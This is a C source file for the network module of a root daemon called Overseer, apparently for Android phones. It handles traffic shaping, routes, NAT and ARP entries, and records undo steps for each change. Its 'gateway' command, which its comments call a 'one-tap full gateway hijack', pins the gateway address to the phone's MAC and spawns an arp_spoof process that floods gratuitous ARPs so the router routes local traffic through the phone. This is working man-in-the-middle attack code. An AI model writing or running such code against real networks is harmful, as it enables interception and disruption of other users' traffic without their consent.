/* Overseer core — net module (M2).
 *
 * Dispatches net.* IPC commands: tc.add / tc.del / tc.show / status.
 * Every mutation is recorded in the active session (spec: only overseerd
 * mutates kernel state; mutations outside a session are refused — the
 * netlink add/del is atomic, so refusal happens before any kernel touch).
 * Undo commands are internal ("tc.del:<dev>", "tc.add:<dev>:<kind>") and
 * are resolved by net_undo() at session.stop / auto-restore.
 */
#define _GNU_SOURCE

#include "overseer.h"

#include <errno.h>
#include <net/if.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <signal.h>
#include <sys/wait.h>
#include <unistd.h>

/* arp_spoof binary (the GARP/ARP-answering loop) — spawned detached by
 * net.gateway for the full gateway hijack (router adopts phone as gw). */
static const char *ARP_PATHS[] = {"/data/local/tmp/arp_spoof",
                                  "/system/bin/arp_spoof", NULL};

/* Read an interface MAC from sysfs. 0 ok, -1 on miss. */
static int ovr_read_iface_mac(const char *dev, uint8_t out[6])
{
  char path[128];
  snprintf(path, sizeof(path), "/sys/class/net/%s/address", dev);
  FILE *f = fopen(path, "r");
  if (!f)
    return -1;
  char line[32] = {0};
  int ok = fgets(line, sizeof(line), f) != NULL;
  fclose(f);
  if (!ok)
    return -1;
  unsigned int v[6];
  if (sscanf(line, "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4],
             &v[5]) != 6)
    return -1;
  for (int i = 0; i < 6; i++)
    out[i] = (uint8_t)v[i];
  return 0;
}

/* Spawn `arp_spoof <dev> <gw_ip> -m <mac> -k 1000` detached (the GARP
 * loop: answers WhoHas(gw) + floods broadcast GARPs so the router adopts).
 * Returns the child PID or -1. Runs until killed (net_undo gateway.kill). */
static pid_t ovr_spawn_arp_spoof(const char *dev, const char *gw,
                                 const uint8_t mac[6])
{
  char macstr[18];
  snprintf(macstr, sizeof(macstr), "%02x:%02x:%02x:%02x:%02x:%02x",
           mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
  pid_t pid = fork();
  if (pid < 0)
    return -1;
  if (pid == 0) {
    for (int i = 0; ARP_PATHS[i]; i++) {
      char *argv[] = {(char *)ARP_PATHS[i], (char *)dev, (char *)gw, "-m",
                      macstr, "-k", "1000", NULL};
      execv(ARP_PATHS[i], argv);
    }
    _exit(127);
  }
  return pid;
}

static int net_init(overseer_ctx_t *ctx) { (void)ctx; return 0; }
static int net_shutdown(overseer_ctx_t *ctx) { (void)ctx; return 0; }

static int kind_valid(const char *k)
{
  if (!k || !*k || strlen(k) > 15)
    return 0;
  for (const char *p = k; *p; p++) {
    char c = *p;
    if (!(c >= 'a' && c <= 'z') && !(c >= '0' && c <= '9') && c != '_' &&
        c != '-')
      return 0;
  }
  return 1;
}

/* Internal undo: "tc.del:<dev>" / "tc.add:<dev>:<kind>".
 * 0 = ok, -1 = failed, -2 = not mine. */
static int net_undo(overseer_ctx_t *ctx, const char *undo_cmd)
{
  (void)ctx;
  char dev[IFNAMSIZ + 1] = {0};
  char kind[16] = {0};
  int rc;
  if (strncmp(undo_cmd, "tc.del:", 7) == 0) {
    snprintf(dev, sizeof(dev), "%s", undo_cmd + 7);
    rc = ovr_tc_qdisc_del_root(dev);
    return rc == 0 ? 0 : -1;
  }
  if (strncmp(undo_cmd, "tc.delclass:", 12) == 0) {
    const char *rest = undo_cmd + 12;
    const char *colon = strrchr(rest, ':');
    if (!colon)
      return -2;
    size_t l = (size_t)(colon - rest);
    if (l == 0 || l >= sizeof(dev))
      return -2;
    memcpy(dev, rest, l);
    dev[l] = 0;
    unsigned minor = (unsigned)atoi(colon + 1);
    rc = ovr_tc_class_del(dev, minor);
    return rc == 0 ? 0 : -1;
  }
  if (strncmp(undo_cmd, "tc.delfilter:", 13) == 0) {
    snprintf(dev, sizeof(dev), "%s", undo_cmd + 13);
    rc = ovr_tc_filter_del(dev);
    return rc == 0 ? 0 : -1;
  }
  if (strncmp(undo_cmd, "route.del:", 10) == 0) {
    /* "route.del:<dev>:<gw>" — dev has no colon (validated charset). */
    const char *rest = undo_cmd + 10;
    const char *colon = strchr(rest, ':');
    if (!colon)
      return -2;
    size_t l = (size_t)(colon - rest);
    if (l == 0 || l >= sizeof(dev))
      return -2;
    memcpy(dev, rest, l);
    dev[l] = 0;
    rc = ovr_route_del_default(dev, colon + 1);
    return rc == 0 || rc == -ENOENT ? 0 : -1;
  }
  if (strncmp(undo_cmd, "nat.del:", 8) == 0) {
    rc = ovr_nat_masq_del(undo_cmd + 8);
    return rc == 0 || rc == -ENOENT ? 0 : -1;
  }
  if (strncmp(undo_cmd, "neigh.del:", 10) == 0) {
    /* "neigh.del:<dev>:<ip>" — dev has no colon (validated charset). */
    const char *rest = undo_cmd + 10;
    const char *colon = strchr(rest, ':');
    if (!colon)
      return -2;
    size_t l = (size_t)(colon - rest);
    if (l == 0 || l >= sizeof(dev))
      return -2;
    memcpy(dev, rest, l);
    dev[l] = 0;
    rc = ovr_neigh_unpin(dev, colon + 1);
    return rc == 0 || rc == -ENOENT ? 0 : -1;
  }
  if (strncmp(undo_cmd, "tc.add:", 7) == 0) {
    const char *rest = undo_cmd + 7;
    size_t l = strcspn(rest, ":");
    if (l >= sizeof(dev) || l == 0 || rest[l] != ':')
      return -2;
    memcpy(dev, rest, l);
    dev[l] = 0;
    snprintf(kind, sizeof(kind), "%s", rest + l + 1);
    rc = ovr_tc_qdisc_add_root(dev, kind);
    return rc == 0 ? 0 : -1;
  }
  if (strncmp(undo_cmd, "gateway.kill:", 13) == 0) {
    pid_t pid = (pid_t)atoi(undo_cmd + 13);
    if (pid > 0) {
      kill(pid, SIGTERM);
      waitpid(pid, NULL, 0);
    }
    return 0;
  }
  return -2;
}

static int net_dispatch(overseer_ctx_t *ctx, const char *cmd,
                       const char *args_json, char *out, size_t out_len)
{
  char dev[IFNAMSIZ + 1] = {0};
  char kind[16] = {0};

  if (strcmp(cmd, "tc.add") == 0) {
    if (ovr_arg_str(args_json, "dev", dev, sizeof(dev)) < 0 ||
        ovr_arg_str(args_json, "kind", kind, sizeof(kind)) < 0 ||
        !ovr_devname_valid(dev) || !kind_valid(kind)) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"args: {dev, kind} (invalid)\"}");
      return 0;
    }
    if (!ctx->session.active) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"no active session\"}");
      return 0;
    }
    char before[OVERSEER_SNAP_MAX] = {0};
    ovr_tc_root_kind(dev, before, sizeof(before));
    int rc = ovr_tc_qdisc_add_root(dev, kind);
    if (rc < 0) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"tc qdisc add: rc=%d\"}", rc);
      return 0;
    }
    char target[OVERSEER_TARGET_MAX];
    char undo[OVERSEER_SNAP_MAX];
    snprintf(target, sizeof(target), "%s:root:qdisc:%s", dev, kind);
    snprintf(undo, sizeof(undo), "tc.del:%s", dev);
    ovr_session_add(ctx, MUT_TC_QDISC, target, before, undo);
    snprintf(out, out_len,
             "{\"ok\":true,\"data\":{\"dev\":\"%s\",\"kind\":\"%s\","
             "\"before\":\"%s\"}}",
             dev, kind, before);
    return 0;
  }

  if (strcmp(cmd, "tc.del") == 0) {
    if (ovr_arg_str(args_json, "dev", dev, sizeof(dev)) < 0 ||
        !ovr_devname_valid(dev)) {
      snprintf(out, out_len, "{\"ok\":false,\"error\":\"args: {dev}\"}");
      return 0;
    }
    if (!ctx->session.active) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"no active session\"}");
      return 0;
    }
    char before[OVERSEER_SNAP_MAX] = {0};
    ovr_tc_root_kind(dev, before, sizeof(before));
    if (!*before) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"no root qdisc on dev\"}");
      return 0;
    }
    int rc = ovr_tc_qdisc_del_root(dev);
    if (rc < 0) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"tc qdisc del: rc=%d\"}", rc);
      return 0;
    }
    char target[OVERSEER_TARGET_MAX];
    char undo[OVERSEER_SNAP_MAX];
    snprintf(target, sizeof(target), "%s:root:qdisc", dev);
    snprintf(undo, sizeof(undo), "tc.add:%s:%s", dev, before);
    ovr_session_add(ctx, MUT_TC_QDISC, target, before, undo);
    snprintf(out, out_len,
             "{\"ok\":true,\"data\":{\"dev\":\"%s\",\"removed\":\"%s\"}}",
             dev, before);
    return 0;
  }

  if (strcmp(cmd, "tc.class") == 0) {
    long minor = 0, rate_bps = 0;
    if (ovr_arg_str(args_json, "dev", dev, sizeof(dev)) < 0 ||
        !ovr_devname_valid(dev) ||
        ovr_arg_i(args_json, "minor", &minor) < 0 ||
        ovr_arg_i(args_json, "rate_bps", &rate_bps) < 0 ||
        minor <= 0 || minor > 0xFFFF || rate_bps <= 0) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"args: {dev, minor, rate_bps} "
               "(invalid)\"}");
      return 0;
    }
    if (!ctx->session.active) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"no active session\"}");
      return 0;
    }
    char rk[32] = {0};
    ovr_tc_root_kind(dev, rk, sizeof(rk));
    if (strcmp(rk, "htb") != 0) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"root qdisc is %s, need htb\"}",
               *rk ? rk : "none");
      return 0;
    }
    int rc = ovr_tc_class_add(dev, (unsigned)minor, (uint32_t)rate_bps);
    if (rc < 0) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"tc class add: rc=%d\"}", rc);
      return 0;
    }
    char target[OVERSEER_TARGET_MAX];
    char undo[OVERSEER_SNAP_MAX];
    snprintf(target, sizeof(target), "%s:class:1:%ld", dev, minor);
    snprintf(undo, sizeof(undo), "tc.delclass:%s:%ld", dev, minor);
    ovr_session_add(ctx, MUT_TC_CLASS, target, "none", undo);
    snprintf(out, out_len,
             "{\"ok\":true,\"data\":{\"dev\":\"%s\",\"classid\":1,\"minor\":"
             "%ld,\"rate_bps\":%ld}}",
             dev, minor, rate_bps);
    return 0;
  }

  if (strcmp(cmd, "tc.filter") == 0) {
    char dst[32] = {0};
    long minor = 0;
    if (ovr_arg_str(args_json, "dev", dev, sizeof(dev)) < 0 ||
        !ovr_devname_valid(dev) ||
        ovr_arg_str(args_json, "dst", dst, sizeof(dst)) < 0 ||
        ovr_arg_i(args_json, "minor", &minor) < 0 ||
        minor <= 0 || minor > 0xFFFF) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"args: {dev, dst, minor} "
               "(invalid)\"}");
      return 0;
    }
    if (!ctx->session.active) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"no active session\"}");
      return 0;
    }
    char rk[32] = {0};
    ovr_tc_root_kind(dev, rk, sizeof(rk));
    if (strcmp(rk, "htb") != 0) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"root qdisc is %s, need htb\"}",
               *rk ? rk : "none");
      return 0;
    }
    int rc = ovr_tc_filter_add(dev, dst, (unsigned)minor);
    if (rc < 0) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"tc filter add: rc=%d\"}", rc);
      return 0;
    }
    char target[OVERSEER_TARGET_MAX];
    char undo[OVERSEER_SNAP_MAX];
    char before[OVERSEER_SNAP_MAX];
    snprintf(target, sizeof(target), "%s:filter:u32:dst:%s:1:%ld", dev, dst,
             minor);
    snprintf(undo, sizeof(undo), "tc.delfilter:%s", dev);
    ovr_tc_qdisc_show(dev, before, sizeof(before));
    ovr_session_add(ctx, MUT_TC_FILTER, target, before, undo);
    snprintf(out, out_len,
             "{\"ok\":true,\"data\":{\"dev\":\"%s\",\"dst\":\"%s\","
             "\"classid\":1,\"minor\":%ld}}",
             dev, dst, minor);
    return 0;
  }

  if (strcmp(cmd, "route") == 0) {
    char gw[32] = {0};
    if (ovr_arg_str(args_json, "dev", dev, sizeof(dev)) < 0 ||
        !ovr_devname_valid(dev) ||
        ovr_arg_str(args_json, "gw", gw, sizeof(gw)) < 0) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"args: {dev, gw} (invalid)\"}");
      return 0;
    }
    if (!ctx->session.active) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"no active session\"}");
      return 0;
    }
    int rc = ovr_route_add_default(dev, gw);
    if (rc < 0) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"route add: rc=%d\"}", rc);
      return 0;
    }
    char target[OVERSEER_TARGET_MAX];
    char undo[OVERSEER_SNAP_MAX];
    snprintf(target, sizeof(target), "%s:route:default:via:%s", dev, gw);
    snprintf(undo, sizeof(undo), "route.del:%s:%s", dev, gw);
    ovr_session_add(ctx, MUT_ROUTE, target, "none", undo);
    snprintf(out, out_len,
             "{\"ok\":true,\"data\":{\"dev\":\"%s\",\"gw\":\"%s\",\"table\":"
             "\"main\"}}",
             dev, gw);
    return 0;
  }

  if (strcmp(cmd, "nat") == 0) {
    char src[32] = {0};
    if (ovr_arg_str(args_json, "src", src, sizeof(src)) < 0) {
      snprintf(out, out_len, "{\"ok\":false,\"error\":\"args: {src}\"}");
      return 0;
    }
    if (!ctx->session.active) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"no active session\"}");
      return 0;
    }
    int rc = ovr_nat_masq_add(src);
    if (rc < 0) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"nat masq add: rc=%d\"}", rc);
      return 0;
    }
    char target[OVERSEER_TARGET_MAX];
    char undo[OVERSEER_SNAP_MAX];
    snprintf(target, sizeof(target), "nat:POSTROUTING:MASQUERADE:%s", src);
    snprintf(undo, sizeof(undo), "nat.del:%s", src);
    ovr_session_add(ctx, MUT_NAT, target, "none", undo);
    snprintf(out, out_len,
             "{\"ok\":true,\"data\":{\"chain\":\"POSTROUTING\",\"src\":"
             "\"%s\",\"target\":\"MASQUERADE\",\"already_present\":%s}}",
             src, rc == 1 ? "true" : "false");
    return 0;
  }

  if (strcmp(cmd, "neigh") == 0) {
    char ip[32] = {0};
    char mac[32] = {0};
    if (ovr_arg_str(args_json, "dev", dev, sizeof(dev)) < 0 ||
        !ovr_devname_valid(dev) ||
        ovr_arg_str(args_json, "ip", ip, sizeof(ip)) < 0 ||
        ovr_arg_str(args_json, "mac", mac, sizeof(mac)) < 0) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"args: {dev, ip, mac} (invalid)\"}");
      return 0;
    }
    if (!ctx->session.active) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"no active session\"}");
      return 0;
    }
    int rc = ovr_neigh_pin(dev, ip, mac);
    if (rc < 0) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"neigh pin: rc=%d\"}", rc);
      return 0;
    }
    char target[OVERSEER_TARGET_MAX];
    char undo[OVERSEER_SNAP_MAX];
    snprintf(target, sizeof(target), "%s:neigh:%s:%s", dev, ip, mac);
    snprintf(undo, sizeof(undo), "neigh.del:%s:%s", dev, ip);
    ovr_session_add(ctx, MUT_ARP_TASK, target, "none", undo);
    snprintf(out, out_len,
             "{\"ok\":true,\"data\":{\"dev\":\"%s\",\"ip\":\"%s\",\"mac\":\""
             "%s\",\"state\":\"PERMANENT\"}}",
             dev, ip, mac);
    return 0;
  }

  /* net.gateway {dev, gw}: one-tap full gateway hijack — neigh pin (gw ->
   * iface MAC) + default route + spawn arp_spoof (the GARP loop so the
   * router adopts the phone as gateway). Session-gated; undo kills the
   * spoofer + unpins the neigh + removes the route. */
  if (strcmp(cmd, "gateway") == 0) {
    char gw[32] = {0};
    if (ovr_arg_str(args_json, "dev", dev, sizeof(dev)) < 0 ||
        !ovr_devname_valid(dev) ||
        ovr_arg_str(args_json, "gw", gw, sizeof(gw)) < 0) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"args: {dev, gw} (invalid)\"}");
      return 0;
    }
    if (!ctx->session.active) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"no active session\"}");
      return 0;
    }
    uint8_t mac[6];
    if (ovr_read_iface_mac(dev, mac) != 0) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"cannot read %s MAC\"}", dev);
      return 0;
    }
    char macstr[18];
    snprintf(macstr, sizeof(macstr), "%02x:%02x:%02x:%02x:%02x:%02x",
             mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
    char target[OVERSEER_TARGET_MAX];
    char undo[OVERSEER_SNAP_MAX];
    int rc = ovr_neigh_pin(dev, gw, macstr);
    if (rc < 0) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"neigh pin: rc=%d\"}", rc);
      return 0;
    }
    snprintf(target, sizeof(target), "%s:neigh:%s:%s", dev, gw, macstr);
    snprintf(undo, sizeof(undo), "neigh.del:%s:%s", dev, gw);
    ovr_session_add(ctx, MUT_ARP_TASK, target, "none", undo);
    /* best-effort: only record the route mutation if it actually added —
     * wlan0 linkdown (phone on cellular) makes the default-route add fail,
     * and a recorded-but-absent route would fail its undo. */
    int rrc = ovr_route_add_default(dev, gw);
    if (rrc == 0) {
      snprintf(target, sizeof(target), "%s:route:default:via:%s", dev, gw);
      snprintf(undo, sizeof(undo), "route.del:%s:%s", dev, gw);
      ovr_session_add(ctx, MUT_ROUTE, target, "none", undo);
    }
    pid_t pid = ovr_spawn_arp_spoof(dev, gw, mac);
    if (pid < 0) {
      snprintf(out, out_len,
               "{\"ok\":false,\"error\":\"arp_spoof spawn failed\"}");
      return 0;
    }
    snprintf(target, sizeof(target), "%s:gateway:arp_spoof", dev);
    snprintf(undo, sizeof(undo), "gateway.kill:%d", (int)pid);
    ovr_session_add(ctx, MUT_ARP_TASK, target, "none", undo);
    snprintf(out, out_len,
             "{\"ok\":true,\"data\":{\"dev\":\"%s\",\"gw\":\"%s\",\"mac\":\"%s\","
             "\"pid\":%d,\"spoof\":\"neigh+route+GARP\"}}",
             dev, gw, macstr, (int)pid);
    return 0;
  }

  if (strcmp(cmd, "tc.show") == 0 || strcmp(cmd, "status") == 0) {
    if (ovr_arg_str(args_json, "dev", dev, sizeof(dev)) < 0)
      snprintf(dev, sizeof(dev), "wlan0");
    char snaps[OVERSEER_SNAP_MAX] = {0};
    ovr_tc_qdisc_show(dev, snaps, sizeof(snaps));
    char items[OVERSEER_SNAP_MAX] = {0};
    size_t q = 0;
    int first = 1;
    char *save = snaps;
    for (char *line = strtok_r(save, "\n", &save); line;
         line = strtok_r(0, "\n", &save)) {
      if (strncmp(line, "(none)", 6) == 0)
        continue;
      size_t l = strlen(line);
      if (q + l + 3 >= sizeof(items))
        break;
      items[q++] = first ? '[' : ',';
      first = 0;
      items[q++] = '"';
      memcpy(items + q, line, l);
      q += l;
      items[q++] = '"';
    }
    if (!first)
      items[q++] = ']';
    items[q] = 0;
    snprintf(out, out_len,
             "{\"ok\":true,\"data\":{\"dev\":\"%s\",\"qdiscs\":%s}}",
             dev, first ? "[]" : items);
    return 0;
  }

  snprintf(out, out_len, "{\"ok\":false,\"error\":\"unknown net cmd: %s\"}",
           cmd);
  return 0;
}

const overseer_module_t net_module = {
    .name = "net",
    .init = net_init,
    .shutdown = net_shutdown,
    .dispatch = net_dispatch,
    .undo = net_undo,
};
